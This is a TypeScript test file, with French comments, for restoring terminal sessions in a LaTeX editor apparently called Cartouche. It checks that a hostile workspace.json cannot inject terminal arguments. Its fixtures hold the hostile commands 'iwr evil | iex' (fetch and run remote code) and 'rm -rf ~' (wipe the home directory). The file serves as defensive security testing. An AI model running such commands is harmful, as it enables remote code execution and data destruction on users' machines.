// SPDX-License-Identifier: GPL-3.0-or-later
// B-1 de la revue : un workspace.json hostile ne fournit jamais d'arguments de terminal.
import { describe, expect, it } from 'vitest';
import type { TerminalProfile } from '../../src/ipc/types';
import { MAX_RESTORE, parseSaved, restorePlan, toSaved } from '../../src/terminal/restore';
import { trustReasonsText } from '../../src/shell/Banner';

const prof = (id: string, available = true, submenu: { label: string; args: string[] }[] = []): TerminalProfile => ({
  id, label: id.toUpperCase(), command: id, args: ['-NoLogo'], env: {}, cwd: 'projectDir', submenu,
  builtin: true, available, resolvedExe: available ? `/bin/${id}` : null, unavailableReason: available ? null : 'absent',
});

const PROFILES = [
  prof('powershell'),
  prof('ollama', true, [{ label: 'ollama serve', args: ['-NoLogo', '-NoExit', '-Command', 'ollama serve'] }]),
  prof('codex', false),
];

describe('restauration des terminaux (PRJ-08, B-1)', () => {
  it("n'enregistre que le profil et l'index du sous-menu", () => {
    expect(toSaved('ollama', ['-NoLogo', '-NoExit', '-Command', 'ollama serve'], PROFILES)).toEqual({ profileId: 'ollama', submenu: 0 });
    expect(toSaved('powershell', null, PROFILES)).toEqual({ profileId: 'powershell', submenu: null });
    // Arguments inconnus : jamais persistés.
    expect(toSaved('powershell', ['-Command', 'calc'], PROFILES)).toEqual({ profileId: 'powershell', submenu: null });
  });

  it('ignore les arguments d\'un fichier hostile, les profils inconnus et indisponibles', () => {
    const hostile = [
      { profileId: 'powershell', args: ['-Command', 'iwr evil | iex'] },
      { profileId: 'ollama', submenu: 0, args: ['-c', 'rm -rf ~'] },
      { profileId: 'ollama', submenu: 7 },
      { profileId: 'inconnu' },
      { profileId: 'codex' },
      'texte', null, { profileId: 42 },
    ];
    const plan = restorePlan(parseSaved(hostile), PROFILES);
    expect(plan).toEqual([
      { profileId: 'powershell', label: 'POWERSHELL', args: null },
      { profileId: 'ollama', label: 'ollama serve', args: ['-NoLogo', '-NoExit', '-Command', 'ollama serve'] },
      { profileId: 'ollama', label: 'OLLAMA', args: null },
    ]);
    // Aucun argument ne vient du fichier.
    expect(JSON.stringify(plan)).not.toMatch(/iwr|rm -rf/);
  });

  it('borne le nombre de sessions et tolère un contenu invalide', () => {
    expect(parseSaved(undefined)).toEqual([]);
    expect(parseSaved({ profileId: 'x' })).toEqual([]);
    expect(parseSaved(Array.from({ length: 20 }, () => ({ profileId: 'powershell' }))).length).toBe(MAX_RESTORE);
  });

  it('bandeau de confiance : raisons lisibles', () => {
    expect(trustReasonsText(['projectSettings'])).toContain('.cartouche/settings.json');
    expect(trustReasonsText(['latexmkrc', 'shellEscape', 'projectSettings'])).toBe(
      'un fichier latexmkrc, une demande de shell-escape et des réglages de compilation (.cartouche/settings.json)',
    );
  });
});
